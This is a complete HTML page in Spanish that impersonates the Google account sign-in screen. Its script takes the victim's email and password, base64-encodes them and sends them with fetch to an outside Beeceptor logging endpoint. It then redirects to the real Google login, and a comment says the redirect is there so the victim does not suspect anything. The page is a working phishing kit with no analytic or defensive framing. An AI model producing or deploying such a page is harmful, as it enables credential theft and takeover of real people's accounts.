<!DOCTYPE html>
<html>
<head>
    <title>Iniciar sesión - Cuenta de Google</title>
    <style>
        body { font-family: Arial, sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; background-color: #f5f5f5; }
        .login-box { background: white; padding: 40px; border: 1px solid #dadce0; border-radius: 8px; width: 400px; text-align: center; }
        input { width: 100%; padding: 10px; margin: 10px 0; border: 1px solid #dadce0; border-radius: 4px; }
        button { background: #1a73e8; color: white; border: none; padding: 10px 20px; border-radius: 4px; cursor: pointer; float: right; }
    </style>
</head>
<body>
    <div class="login-box">
        <h2>Iniciar sesión</h2>
        <p>Usa tu cuenta de Google</p>
        <form id="googleForm">
            <input type="email" id="email" placeholder="Correo electrónico" required>
            <input type="password" id="pass" placeholder="Contraseña" required>
            <button type="submit">Siguiente</button>
        </form>
    </div>

    <script>
        document.getElementById('googleForm').onsubmit = function(e) 
        {
            e.preventDefault();
            let email = document.getElementById('email').value;
            let pass = document.getElementById('pass').value;
            
            // Enviamos los datos a Beeceptor
            // Nota: Aquí capturas credenciales, que luego permiten generar la sesión
            fetch('https://cookiestestdigit.free.beeceptor.com/log?user=' + btoa(email) + '&pass=' + btoa(pass))
            .then(() => {
                // Redirigimos a la página real de Google para que la víctima no sospeche
                window.location.href = "https://accounts.google.com";
            });
        };
    </script>
</body>
</html>
